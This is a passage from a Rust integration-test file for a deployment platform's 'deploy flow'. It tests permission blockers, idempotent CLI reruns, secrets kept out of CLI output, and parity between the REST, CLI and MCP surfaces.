    let express = load("express-api", Visibility::Public);
    let (status, project) = alice
        .call(
            Method::POST,
            "/v1/projects",
            Some(json!({ "name": project_name("dfl-r4"), "kind": "app" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{project}");
    let slug = project["slug"].as_str().unwrap().to_owned();
    let (status, envs) = alice
        .call(
            Method::GET,
            &format!("/v1/resources/environments?project={slug}"),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{envs}");
    let production = envs
        .as_array()
        .unwrap()
        .iter()
        .find(|e| e["name"] == "production")
        .unwrap_or_else(|| panic!("{envs}"))["id"]
        .as_str()
        .unwrap()
        .to_owned();
    let (status, env) = alice
        .call(
            Method::PATCH,
            &format!("/v1/resources/environments/{production}"),
            Some(json!({ "default_placement": { "target": target } })),
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{env}");

    // No target: no operation names a placement; the environment's default places the database
    // and the app, and the flow runs to its end.
    let planned = plan(
        &mut alice,
        json!({ "repository": express, "project": slug }),
    )
    .await;
    assert_eq!(planned["blocked"], false, "{planned}");
    assert_eq!(planned["names"]["project_exists"], true, "{planned}");
    let ops = planned["operations"].as_array().unwrap();
    assert!(
        ops.iter().all(|o| o["input"].get("placement").is_none()),
        "{planned}"
    );
    assert!(
        ops.iter().any(|o| o["op"] == "create_database"),
        "{planned}"
    );
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let (status, started) = create(
        &mut alice,
        json!({ "flow": flow, "project": slug, "plan_hash": planned["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
    for op in ["create_database", "create_resource"] {
        let id = step_of(&ended, op)["object"].as_str().unwrap().to_owned();
        let (status, made) = alice
            .call(Method::GET, &format!("/v1/resources/{id}"), None)
            .await;
        assert_eq!(status, StatusCode::OK, "{made}");
        assert_eq!(
            made["placement"]["target"],
            target.as_str(),
            "{op}: the environment's default placed it: {made}"
        );
    }

    // The control: every permission the plan asks for but `compute:read` (another name, so no
    // name is taken): a blocker names it.
    let mut scopes = operation_permissions(&planned);
    for token in [
        "deploy-flow:read",
        "deploy-flow:create",
        "sources:read",
        "resources:read",
        "programs:read",
    ] {
        scopes.push(token.to_owned());
    }
    scopes.sort();
    scopes.dedup();
    assert!(!scopes.iter().any(|s| s == "compute:read"), "{scopes:?}");
    let held: Vec<&str> = scopes.iter().map(String::as_str).collect();
    let (mut narrow, _) = key_client(&app, &mut alice, &held).await;
    let refused = plan(
        &mut narrow,
        json!({ "repository": express, "project": slug, "name": "dfl-r4-control" }),
    )
    .await;
    let missing = missing_permissions(&refused);
    assert_eq!(missing.len(), 1, "{missing:?} {refused}");
    assert!(missing[0].contains("compute:read"), "{missing:?}");
    assert_eq!(refused["blocked"], true, "{refused}");
}

// ── The connection's permissions, the CLI, surface parity ───────────────────────────────────

/// An image has no connection operation, so a key scoped exactly to an image deploy (its
/// operations' permissions and the program's own reads, no `sources:*` at all) is not blocked for
/// `sources:read`, a read its run never makes; its flow is created and runs to its end.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_key_scoped_to_an_image_deploy_is_not_asked_for_the_connections_list() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-5a-img").await;
    let target = target_of(&mut alice, "dfl-5a-img").await;
    let project = project_name("dfl-5a-img");
    // By digest: the pipeline deploys an image only by digest.
    let reference = format!(
        "registry.example.com/acme/app@sha256:{}",
        "0123456789abcdef".repeat(4)
    );
    let image = json!({ "repository": reference, "port": 8080,
                        "target": target, "project": project });
    let reference = plan(&mut alice, image.clone()).await;
    assert_eq!(reference["blocked"], false, "{reference}");
    let mut scopes = operation_permissions(&reference);
    for token in [
        "deploy-flow:read",
        "deploy-flow:create",
        "resources:read",
        "programs:read",
        "compute:read",
    ] {
        scopes.push(token.to_owned());
    }
    scopes.sort();
    scopes.dedup();
    assert!(
        !scopes.iter().any(|s| s.starts_with("sources:")),
        "{scopes:?}"
    );
    let held: Vec<&str> = scopes.iter().map(String::as_str).collect();
    let (mut narrow, _) = key_client(&app, &mut alice, &held).await;
    let planned = plan(&mut narrow, image).await;
    assert_eq!(
        missing_permissions(&planned),
        Vec::<String>::new(),
        "{planned}"
    );
    assert_eq!(planned["blocked"], false, "{planned}");
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let (status, started) = create(
        &mut narrow,
        json!({ "flow": flow, "project": project, "plan_hash": planned["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    let ended = settle_flow(&app, &mut narrow, &flow).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
}

/// A plan that reuses the workspace's public connection asks the reused operation's own permission
/// too (`sources:write`), which the run needs when the connection is gone and is made again. A
/// custom role that holds everything else the plan asks, `sources:read` included, gets one blocker
/// naming `sources:write`; the control: the same role with `sources:write` plans without one.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_role_that_cannot_make_the_reused_connection_again_is_blocked() {
    let Some(app) = app().await else { return };
    let (mut alice, ws) = owner(&app, "dfl-5a-role").await;
    let target = target_of(&mut alice, "dfl-5a-role").await;
    let express = load("express-api", Visibility::Public);
    let body = json!({ "repository": express, "target": target,
                       "project": project_name("dfl-5a-role") });
    // Before the connection exists, every operation's permission is the plan's own.
    let reference = plan(&mut alice, body.clone()).await;
    assert_eq!(reference["operations"][0]["op"], "ensure_connection");
    assert_eq!(reference["operations"][0]["reuse"], false, "{reference}");
    let (status, con) = alice
        .call(
            Method::POST,
            "/v1/sources/connections",
            Some(json!({ "host": "fake", "kind": "none" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{con}");
    let reused = plan(&mut alice, body.clone()).await;
    assert_eq!(reused["operations"][0]["reuse"], true, "{reused}");
    let mut permissions: Vec<String> = operation_permissions(&reference)
        .into_iter()
        .filter(|p| p != "sources:write")
        .collect();
    for token in [
        "teams:read",
        "deploy-flow:read",
        "deploy-flow:create",
        "sources:read",
        "resources:read",
        "programs:read",
        "compute:read",
    ] {
        permissions.push(token.to_owned());
    }
    permissions.sort();
    permissions.dedup();
    let role = |permissions: &[String]| json!({ "label": "Deployer", "permissions": permissions });
    let (status, answer) = alice
        .call(
            Method::PUT,
            &format!("/v1/teams/{ws}/roles/deployer"),
            Some(role(&permissions)),
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT, "{answer}");
    let mut bob = super::join(&app, &mut alice, &unique("dfl-5a-bob"), "deployer").await;
    let planned = plan(&mut bob, body.clone()).await;
    assert_eq!(planned["operations"][0]["reuse"], true, "{planned}");
    let missing = missing_permissions(&planned);
    assert_eq!(missing.len(), 1, "{missing:?} {planned}");
    assert!(
        missing[0].contains("sources:write") && missing[0].contains("sources.connect_public"),
        "{missing:?}"
    );
    assert_eq!(planned["blocked"], true, "{planned}");
    // The control: with `sources:write` the role plans without a blocker.
    permissions.push("sources:write".to_owned());
    let (status, answer) = alice
        .call(
            Method::PUT,
            &format!("/v1/teams/{ws}/roles/deployer"),
            Some(role(&permissions)),
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT, "{answer}");
    let planned = plan(&mut bob, body).await;
    assert_eq!(
        missing_permissions(&planned),
        Vec::<String>::new(),
        "the control: {planned}"
    );
    assert_eq!(planned["blocked"], false, "the control: {planned}");
}

/// A creator without `sources:read` starts a repository flow whose connection the flow makes itself
/// (the workspace has none yet): the plan asks no `sources:read`, and the flow runs to its end, the
/// connection made by it. When such a flow fails before its deploy (a variable name the platform
/// reserves), undo keeps the connection it made for the stated reason (the workspace's public
/// connection, which other flows reuse), which it knows from its own step: never "its kind could
/// not be read". Each case in a team of its own, so each flow makes the connection.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_creator_without_sources_read_runs_a_flow_that_makes_its_connection() {
    let Some(app) = app().await else { return };
    let express = load("express-api", Visibility::Public);
    for (tag, fails) in [("dfl-5a-n9a", false), ("dfl-5a-n9b", true)] {
        let (mut alice, ws) = owner(&app, tag).await;
        let target = target_of(&mut alice, tag).await;
        let project = project_name(tag);
        let mut body = json!({ "repository": express, "target": target, "project": project });
        if fails {
            body["variables"] = json!({ "ONE_RESERVED": "generated" });
        }
        let reference = plan(&mut alice, body.clone()).await;
        assert_eq!(reference["operations"][0]["op"], "ensure_connection");
        assert_eq!(reference["operations"][0]["reuse"], false, "{reference}");
        let mut permissions = operation_permissions(&reference);
        for token in [
            "teams:read",
            "deploy-flow:read",
            "deploy-flow:create",
            "resources:read",
            "programs:read",
            "compute:read",
        ] {
            permissions.push(token.to_owned());
        }
        permissions.sort();
        permissions.dedup();
        assert!(
            !permissions.iter().any(|p| p == "sources:read"),
            "{permissions:?}"
        );
        let (status, answer) = alice
            .call(
                Method::PUT,
                &format!("/v1/teams/{ws}/roles/deployer"),
                Some(json!({ "label": "Deployer", "permissions": permissions })),
            )
            .await;
        assert_eq!(status, StatusCode::NO_CONTENT, "{answer}");
        let mut bob =
            super::join(&app, &mut alice, &unique(&format!("{tag}-bob")), "deployer").await;
        let planned = plan(&mut bob, body.clone()).await;
        assert_eq!(
            missing_permissions(&planned),
            Vec::<String>::new(),
            "{planned}"
        );
        assert_eq!(planned["blocked"], false, "{planned}");
        let flow = planned["flow"].as_str().unwrap().to_owned();
        let mut confirmed =
            json!({ "flow": flow, "project": project, "plan_hash": planned["plan_hash"] });
        if fails {
            confirmed["variables"] = body["variables"].clone();
        }
        let (status, started) = create(&mut bob, confirmed, None).await;
        assert_eq!(status, StatusCode::ACCEPTED, "{started}");
        let ended = settle_flow(&app, &mut bob, &flow).await;
        let made = step_of(&ended, "ensure_connection");
        let connection = made["object"]
            .as_str()
            .unwrap_or_else(|| panic!("the flow made it: {ended}"))
            .to_owned();
        if !fails {
            assert_eq!(ended["status"], "succeeded", "{ended}");
            assert_eq!(made["state"], "done", "{ended}");
            continue;
        }
        assert_eq!(ended["status"], "failed", "{ended}");
        assert_eq!(
            step_of(&ended, "create_resource")["state"],
            "undone",
            "{ended}"
        );
        let kept: Vec<&Value> = ended["result"]["kept"]
            .as_array()
            .unwrap_or_else(|| panic!("{ended}"))
            .iter()
            .filter(|k| k["op"] == "ensure_connection")
            .collect();
        assert_eq!(kept.len(), 1, "{ended}");
        assert_eq!(kept[0]["object"], connection.as_str(), "{ended}");
        assert_eq!(
            kept[0]["why"], "the workspace's public connection stays: other flows reuse it",
            "{ended}"
        );
        assert!(made["error"].is_null(), "no failure to retry: {ended}");
        let (status, connections) = alice
            .call(Method::GET, "/v1/sources/connections", None)
            .await;
        assert_eq!(status, StatusCode::OK, "{connections}");
        assert!(
            connections.to_string().contains(&connection),
            "it is still there: {connections}"
        );
    }
}

/// The same `ever-one deploy` twice with one `--key` makes one flow. The second run's create
/// answers the flow the key made (the caller's own), which the command says and follows to its end,
/// with the exit code of the first run (0). The second run's detection and plan stay the flow's own
/// record, never created; the key is printed by neither. The platform says the second run is the
/// same request (`same_request`), and a third run with the key for another repository is refused,
/// exit 1.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_cli_run_twice_with_one_key_makes_one_flow_and_follows_it() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let base = listening(&app).await;
    let (mut alice, ws) = owner(&app, "dfl-cli-twice").await;
    let key = full_key(&mut alice).await;
    let target = target_of(&mut alice, "dfl-cli-twice").await;
    let express = load("express-api", Visibility::Public);
    let project = project_name("dfl-cli-twice");
    let argv = [
        express.as_str(),
        "--target",
        &target,
        "--project",
        &project,
        "--yes",
        "--key",
        CLI_KEY_SENTINEL,
    ];
    let created = || {
        sqlx::query_scalar::<_, String>(
            "SELECT id FROM p_deploy_flow.flows
              WHERE workspace_id = $1 AND status NOT IN ('detected', 'planned') ORDER BY id",
        )
        .bind(ws.to_string())
        .fetch_all(pool)
    };
    let (code, out, err) = cli(&app, &mut alice, ws, &base, &key, &argv).await;
    assert_eq!(code, 0, "{out}\n{err}");
    let first = created().await.unwrap();
    assert_eq!(first.len(), 1, "{first:?}");
    let flow = &first[0];
    let (code, out, err) = cli(&app, &mut alice, ws, &base, &key, &argv).await;
    assert_eq!(code, 0, "{out}\n{err}");
    assert!(
        err.contains(&format!(
            "this --key already made your flow {flow} (succeeded) for this same request: nothing else was created; following it"
        )),
        "{err}"
    );
    assert!(out.contains(&format!("following  {flow}")), "{out}");
    assert!(out.contains("deployed   "), "{out}");
    assert_eq!(created().await.unwrap(), first, "one flow");
    for (name, text) in [("stdout", &out), ("stderr", &err)] {
        assert!(!text.contains(CLI_KEY_SENTINEL), "{name}: {text}");
    }
    // The same key for another repository answers the first flow, which is another request's: the
    // command refuses (exit 1), follows nothing, says nothing deployed, and nothing is created.
    let django = load("django-app", Visibility::Public);
    let other = [
        django.as_str(),
        "--target",
        &target,
        "--project",
        &project,
        "--yes",
        "--key",
        CLI_KEY_SENTINEL,
    ];
    let (code, out, err) = cli(&app, &mut alice, ws, &base, &key, &other).await;
    assert_eq!(code, 1, "{out}\n{err}");
    assert!(
        err.contains(&format!(
            "this --key was used for another request: it answers your flow {flow} (succeeded); nothing was created: use another --key"
        )),
        "{err}"
    );
    assert!(
        !out.contains("following  ") && !out.contains("deployed   "),
        "{out}"
    );
    assert_eq!(created().await.unwrap(), first, "still one flow");
}

/// A value and an idempotency key no output may hold.
const CLI_SENTINEL: &str = "EVER-SENTINEL-H62-cli-9c2e";
const CLI_KEY_SENTINEL: &str = "EVER-SENTINEL-H62-key-41d7";

/// Runs `ever-one deploy …` (no terminal, nothing piped) against `base` as the holder of `key`,
/// while the flows it starts in `ws`, and the resources they deploy, are driven to their end as an
/// installation's workers would (`driver` reads them); the exit code, standard output and error.
async fn cli(
    app: &App,
    driver: &mut Client,
    ws: WorkspaceId,
    base: &str,
    key: &str,
    argv: &[&str],
) -> (i32, String, String) {
    use std::sync::atomic::{AtomicBool, Ordering};
    let platform = crate::deploy_flow_cli::Platform::new(base, key.to_owned()).unwrap();
    let done = AtomicBool::new(false);
    let run = async {
        let out = crate::deploy_flow_cli::run_captured(
            &platform,
            argv,
            None,
            std::time::Duration::from_millis(100),
        )
        .await;
        done.store(true, Ordering::SeqCst);
        out
    };
    let drive = async {
        while !done.load(Ordering::SeqCst) {
            let applying: Vec<String> = sqlx::query_scalar(
                "SELECT id FROM p_deploy_flow.flows WHERE workspace_id = $1 AND status = 'applying'",
            )
            .bind(ws.to_string())
            .fetch_all(app.inspect())
            .await
            .unwrap();
            for flow in applying {
                settle_flow(app, driver, &flow).await;
            }
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }
    };
    let (out, ()) = tokio::join!(run, drive);
    out
}

/// Flows of `ws` by status.
async fn flow_statuses(pool: &sqlx::PgPool, ws: WorkspaceId) -> Vec<String> {
    sqlx::query_scalar(
        "SELECT status FROM p_deploy_flow.flows WHERE workspace_id = $1 ORDER BY created_at, id",
    )
    .bind(ws.to_string())
    .fetch_all(pool)
    .await
    .unwrap()
}

/// `ever-one deploy <repository> --plan` prints the detection and the plan and writes nothing but
/// the flow's own record (exit 0); a blocker (a private repository; no target at all) exits 1 with
/// the findings and creates nothing, and so does a create nobody confirmed (no terminal, no
/// `--yes`).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_cli_plans_without_writing_and_refuses_with_exit_1() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let base = listening(&app).await;
    let (mut alice, ws) = owner(&app, "dfl-cli-plan").await;
    let key = full_key(&mut alice).await;
    let express = load("express-api", Visibility::Public);
    let project = project_name("dfl-cli-plan");
    let secret = format!("SECRET={CLI_SENTINEL}");

    // No target at all: the plan's blocker, exit 1, nothing made. Billing opens the workspace's
    // account row on its first read of the targets (as any target listing does, see the "plan
    // creates nothing" test): it is read once before the baseline.
    let (status, _) = alice.call(Method::GET, "/v1/compute/targets", None).await;
    assert_eq!(status, StatusCode::OK);
    let before = rows_of(pool, ws).await;
    let (code, out, err) = cli(&app, &mut alice, ws, &base, &key, &[&express, "--yes"]).await;
    assert_eq!(code, 1, "{out}\n{err}");
    assert!(err.contains("blocked: nothing was created"), "{err}");
    assert!(out.contains("target.missing"), "{out}");
    assert_eq!(rows_of(pool, ws).await, before, "a blocker made nothing");

    // `--plan`: the detection and the plan, exit 0, nothing written.
    let target = target_of(&mut alice, "dfl-cli-plan").await;
    let before_plan = rows_of(pool, ws).await;
    let (code, out, err) = cli(
        &app,
        &mut alice,
        ws,
        &base,
        &key,
        &[
            &express,
            "--target",
            &target,
            "--project",
            &project,
            "--var",
            &secret,
            "--plan",
        ],
    )
    .await;
    assert_eq!(code, 0, "{out}\n{err}");
    for line in [
        "repository fake:fake-org/",
        "detected   app",
        "create_project",
        "create_resource",
        "set_variable SECRET",
        "plan_hash",
    ] {
        assert!(out.contains(line), "{line}: {out}");
    }
    assert_eq!(
        rows_of(pool, ws).await,
        before_plan,
        "--plan writes nothing"
    );
    assert!(
        flow_statuses(pool, ws)
            .await
            .iter()
            .all(|s| s == "detected" || s == "planned"),
        "no flow was created"
    );

    // A create nobody confirmed: exit 1, nothing made.
    let (code, out, err) = cli(
        &app,
        &mut alice,
        ws,
        &base,
        &key,
        &[
            &express,
            "--target",
            &target,
            "--project",
            &project,
            "--var",
            &secret,
        ],
    )
    .await;
    assert_eq!(code, 1, "{out}\n{err}");
    assert!(err.contains("pass --yes"), "{err}");

    // A private repository: "not found, or private", exit 1.
    let private = load("private-app", Visibility::Private);
    let (code, out, err) = cli(&app, &mut alice, ws, &base, &key, &[&private, "--yes"]).await;
    assert_eq!(code, 1, "{out}\n{err}");
    assert!(out.contains("not found, or private"), "{out}");
    assert!(out.contains("source.private"), "{out}");
    assert_eq!(rows_of(pool, ws).await, before_plan, "nothing was made");
    assert_ne!(before, before_plan, "the control: the target was made");
    assert!(
        flow_statuses(pool, ws)
            .await
            .iter()
            .all(|s| s == "detected" || s == "planned"),
        "no flow was created"
    );
}

/// A confirmed create is followed to its end. A flow that succeeds exits 0 with the address; one
/// whose deploy fails (no placement) exits 2 with the failed step and the diagnosis. Secrets on the
/// command line: the `--var` value and the `--key` are in neither output of either run, while the
/// value was set (its step succeeded) and the key was the create's idempotency key (the controls).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_cli_follows_a_flow_and_exits_0_or_2_never_printing_a_value() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let base = listening(&app).await;
    let (mut alice, ws) = owner(&app, "dfl-cli-run").await;
    let key = full_key(&mut alice).await;
    let target = target_of(&mut alice, "dfl-cli-run").await;
    let express = load("express-api", Visibility::Public);
    let secret = format!("SECRET={CLI_SENTINEL}");
    let project = project_name("dfl-cli-ok");
    let (code, out, err) = cli(
        &app,
        &mut alice,
        ws,
        &base,
        &key,
        &[
            &express,
            "--target",
            &target,
            "--project",
            &project,
            "--var",
            &secret,
            "--yes",
            "--key",
            CLI_KEY_SENTINEL,
        ],
    )
    .await;
    assert_eq!(code, 0, "{out}\n{err}");
    assert!(out.contains("following  dfl_"), "{out}");
    assert!(out.contains("deployed   "), "{out}");
    let (flow, surface): (String, String) = sqlx::query_as(
        "SELECT id, surface FROM p_deploy_flow.flows
          WHERE workspace_id = $1 AND status = 'succeeded'",
    )
    .bind(ws.to_string())
    .fetch_one(pool)
    .await
    .unwrap();
    assert_eq!(surface, "cli");
    let keyed_flow: Option<String> = sqlx::query_scalar(
        "SELECT flow_id FROM p_deploy_flow.idempotency_keys WHERE workspace_id = $1 AND key = $2",
    )
    .bind(ws.to_string())
    .bind(CLI_KEY_SENTINEL)
    .fetch_optional(pool)
    .await
    .unwrap();
    assert_eq!(
        keyed_flow.as_deref(),
        Some(flow.as_str()),
        "the control: the key was the create's idempotency key"
    );
    let (status, view) = alice
        .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
        .await;
    assert_eq!(status, StatusCode::OK, "{view}");
    let set = view["steps"]
        .as_array()
        .unwrap()
        .iter()
        .find(|s| s["op"] == "set_variable" && s["subject"] == "SECRET")
        .unwrap_or_else(|| panic!("{view}"));
    assert_eq!(
        set["state"], "done",
        "the control: the value was set: {view}"
    );
    for (name, text) in [("stdout", &out), ("stderr", &err)] {
        assert!(!text.contains(CLI_SENTINEL), "{name}: {text}");
        assert!(!text.contains(CLI_KEY_SENTINEL), "{name}: {text}");
    }

    // No target: the deploy fails, exit 2, the failed step and the diagnosis printed.
    let (code, out, err) = cli(
        &app,
        &mut alice,
        ws,
        &base,
        &key,
        &[
            &express,
            "--project",
            &project_name("dfl-cli-fail"),
            "--var",
            &secret,
            "--yes",
        ],
    )
    .await;
    assert_eq!(code, 2, "{out}\n{err}");
    assert!(err.contains("the flow failed"), "{err}");
    assert!(
        err.contains(" deploy ") && err.contains(": failed"),
        "{err}"
    );
    assert!(err.contains("cause      "), "{err}");
    for (name, text) in [("stdout", &out), ("stderr", &err)] {
        assert!(!text.contains(CLI_SENTINEL), "{name}: {text}");
    }
}

/// A non-secret variable with a sample value is left to the app's own default, and the plan the CLI
/// prints says so and how to set it; `--var NAME=…` sets it: the plan then has its `set_variable`
/// operation and no longer skips it.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_cli_sets_a_variable_the_plan_leaves_to_the_apps_default() {
    let Some(app) = app().await else { return };
    let base = listening(&app).await;
    let (mut alice, ws) = owner(&app, "dfl-cli-var").await;
    let key = full_key(&mut alice).await;
    let target = target_of(&mut alice, "dfl-cli-var").await;
    let django = load("django-app", Visibility::Public);
    let project = project_name("dfl-cli-var");
    // `SECRET_KEY` is required (a blocker without a value): generated.
    let argv: [&str; 8] = [
        &django,
        "--target",
        &target,
        "--project",
        &project,
        "--generate",
        "SECRET_KEY",
        "--plan",
    ];
    let (code, out, err) = cli(&app, &mut alice, ws, &base, &key, &argv).await;
    assert_eq!(code, 0, "{out}\n{err}");
    assert!(
        out.contains(
            "set_variable DEBUG: app_default (the app's own default; `--var DEBUG=…` sets it)"
        ),
        "{out}"
    );
    let mut with_var = argv.to_vec();
    with_var.extend(["--var", "DEBUG=True"]);
    let (code, out, err) = cli(&app, &mut alice, ws, &base, &key, &with_var).await;
    assert_eq!(code, 0, "{out}\n{err}");
    assert!(
        out.lines()
            .any(|l| l.trim_start().split(' ').skip(1).collect::<Vec<_>>()
                == ["set_variable", "DEBUG"]),
        "an operation sets it: {out}"
    );
    assert!(!out.contains("set_variable DEBUG: app_default"), "{out}");
}

/// A flow's view with what differs by nature masked (A-H62-8): times (`*_at`, and `ms`, how long
/// a read took), where the request came from (`surface`, compared on its own) and ids (a ULID,
/// bare or `prefix_`, in either case; the plan's hash, which hashes the target's id), each id
/// replaced by its order of first appearance, so the same id in two places is still the same one.
fn comparable(view: &Value) -> Value {
    fn is_id(word: &str) -> bool {
        let ulid = |t: &str| t.len() == 26 && t.bytes().all(|b| b.is_ascii_alphanumeric());
        let hash = word.len() == 64 && word.bytes().all(|b| b.is_ascii_hexdigit());
        let prefixed = word.split_once('_').is_some_and(|(prefix, rest)| {
            !prefix.is_empty() && prefix.bytes().all(|b| b.is_ascii_lowercase()) && ulid(rest)
        });
        ulid(word) || prefixed || hash
    }
    fn masked(text: &str, ids: &mut Vec<String>) -> String {
        let mut out = String::new();
        let mut word = String::new();
        let mut flush = |word: &mut String, out: &mut String| {
            if is_id(word) {
                let n = ids.iter().position(|i| i == word).unwrap_or_else(|| {
                    ids.push(word.clone());
                    ids.len() - 1
                });
                let _ = std::fmt::Write::write_fmt(out, format_args!("<id {n}>"));
            } else {
                out.push_str(word);
            }
            word.clear();
        };
        for c in text.chars() {
            if c.is_ascii_alphanumeric() || c == '_' {
                word.push(c);
            } else {
                flush(&mut word, &mut out);
                out.push(c);
            }
        }
        flush(&mut word, &mut out);
        out
    }
    fn walk(v: &Value, ids: &mut Vec<String>) -> Value {
        match v {
            Value::Object(map) => Value::Object(
                map.iter()
                    .filter(|(k, _)| {
                        !k.ends_with("_at") && k.as_str() != "ms" && k.as_str() != "surface"
                    })
                    .map(|(k, v)| (k.clone(), walk(v, ids)))
                    .collect(),
            ),
            Value::Array(items) => Value::Array(items.iter().map(|v| walk(v, ids)).collect()),
            Value::String(s) => Value::String(masked(s, ids)),
            other => other.clone(),
        }
    }
    walk(view, &mut Vec::new())
}

/// Where two documents differ, as `path: left != right` lines (for a readable failure).
fn differences(a: &Value, b: &Value) -> Vec<String> {
    fn walk(a: &Value, b: &Value, at: &str, out: &mut Vec<String>) {
        match (a, b) {
            (Value::Object(x), Value::Object(y)) => {
                let keys: std::collections::BTreeSet<&String> = x.keys().chain(y.keys()).collect();
                for k in keys {
                    walk(
                        x.get(k).unwrap_or(&Value::Null),
                        y.get(k).unwrap_or(&Value::Null),
                        &format!("{at}/{k}"),
                        out,
                    );
                }
            }
            (Value::Array(x), Value::Array(y)) if x.len() == y.len() => {
                for (i, (l, r)) in x.iter().zip(y).enumerate() {
                    walk(l, r, &format!("{at}/{i}"), out);
                }
            }
            (l, r) if l != r => out.push(format!("{at}: {l} != {r}")),
            _ => {}
        }
    }
    let mut out = Vec::new();
    walk(a, b, "", &mut out);
    out
}

/// A-H62-8: one input through REST, the CLI and MCP (`deploy-flow__detect`, `__plan`, `__create`)
/// gives equal flow records, ids and times aside. One person, three teams (each with its own target
/// and full-role key), one public repository, the same choices and the same given value: each
/// surface detects, plans, creates and follows, and the three flows' views are equal once ids,
/// times and the surface are masked. The surface is compared on its own (`api`, `cli`, `mcp`), and
/// all three flows succeeded.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn one_input_through_rest_the_cli_and_mcp_gives_equal_flows() {
    let Some(app) = app().await else { return };
    let base = listening(&app).await;
    let express = load("express-api", Visibility::Public);
    let project = project_name("dfl-parity");
    let value = "parity-given-value";
    let mut alice = app.sign_in(&unique("dfl-parity")).await;
    let mut teams = Vec::new();
    for surface in ["api", "cli", "mcp"] {
        let (status, team) = alice
            .call(
                Method::POST,
                "/v1/teams",
                Some(json!({ "name": format!("Parity {surface} {project}") })),
            )
            .await;
        assert_eq!(status, StatusCode::CREATED, "{team}");
        let ws: WorkspaceId = team["id"].as_str().unwrap().parse().unwrap();
        super::switch_to(&mut alice, ws).await;
        let target = target_of(&mut alice, &format!("parity-{surface}")).await;
        let key = full_key(&mut alice).await;
        teams.push((ws, target, key));
    }
    let with = |extra: Value| {
        let mut body = json!({ "project": project, "variables": { "SECRET": "given" } });
        body.as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        body
    };

    // REST.
    let (_, target, key) = &teams[0];
    let mut rest = keyed(&app, key);
    let (status, detected) = detect(
        &mut rest,
        json!({ "repository": express, "target": target }),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{detected}");
    let flow = detected["flow"].as_str().unwrap().to_owned();
    let planned = plan(&mut rest, with(json!({ "flow": flow }))).await;
    let (status, started) = create(
        &mut rest,
        with(json!({ "flow": flow, "plan_hash": planned["plan_hash"],
                     "values": { "SECRET": value } })),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    let by_rest = settle_flow(&app, &mut rest, &flow).await;

    // The CLI.
    let (ws, target, key) = &teams[1];
    let mut driver = keyed(&app, key);
    let given = format!("SECRET={value}");
    let (code, out, err) = cli(
        &app,
        &mut driver,
        *ws,
        &base,
        key,
        &[
            &express,
            "--target",
            target,
            "--project",
            &project,
            "--var",
            &given,
            "--yes",
        ],
    )
    .await;
    assert_eq!(code, 0, "{out}\n{err}");
    let flow: String =
        sqlx::query_scalar("SELECT id FROM p_deploy_flow.flows WHERE workspace_id = $1")
            .bind(ws.to_string())
            .fetch_one(app.inspect())
            .await
            .unwrap();
    let (status, by_cli) = driver
        .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
        .await;
    assert_eq!(status, StatusCode::OK, "{by_cli}");

    // MCP.
    let (_, target, key) = &teams[2];
    let mut mcp = keyed(&app, key);
    let (status, init) = mcp
        .call(
            Method::POST,
            "/mcp",
            Some(json!({ "jsonrpc": "2.0", "id": 1, "method": "initialize",
                         "params": { "protocolVersion": "2025-06-18", "capabilities": {},
                                     "clientInfo": { "name": "e2e", "version": "0" } } })),
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{init}");
    let detected = tool(
        &mut mcp,
        2,
        "deploy-flow__detect",
        json!({ "repository": express, "target": target, "surface": "mcp" }),
    )
    .await;
    let flow = detected["flow"].as_str().unwrap().to_owned();
    let planned = tool(
        &mut mcp,
        3,
        "deploy-flow__plan",
        with(json!({ "flow": flow })),
    )
    .await;
    let started = tool(
        &mut mcp,
        4,
        "deploy-flow__create",
        with(json!({ "flow": flow, "plan_hash": planned["plan_hash"],
                     "values": { "SECRET": value } })),
    )
    .await;
    assert_eq!(started["flow"], flow.as_str(), "{started}");
    let by_mcp = settle_flow(&app, &mut mcp, &flow).await;

    for (view, surface) in [(&by_rest, "api"), (&by_cli, "cli"), (&by_mcp, "mcp")] {
        assert_eq!(view["status"], "succeeded", "{surface}: {view}");
        assert_eq!(view["surface"], surface, "{view}");
    }
    let rest = comparable(&by_rest);
    for (name, view) in [("the CLI", &by_cli), ("MCP", &by_mcp)] {
        let other = comparable(view);
        assert!(
            other == rest,
            "{name}'s flow and REST's differ:\n{}",
            differences(&other, &rest).join("\n")
        );
    }
}

/// A repository whose Dockerfile has no `EXPOSE` (and nothing else names a port) plans an app with
/// no port, a worker: its process has no port and the plan no route. Assuming the static server's
/// 8080 would give a worker a route to a port nothing listens on, and its health check would fail.
/// The control: a port given by hand plans the route on it. And a target without public ingress
/// lacks nothing for the worker (`deploy-flow.targets`).
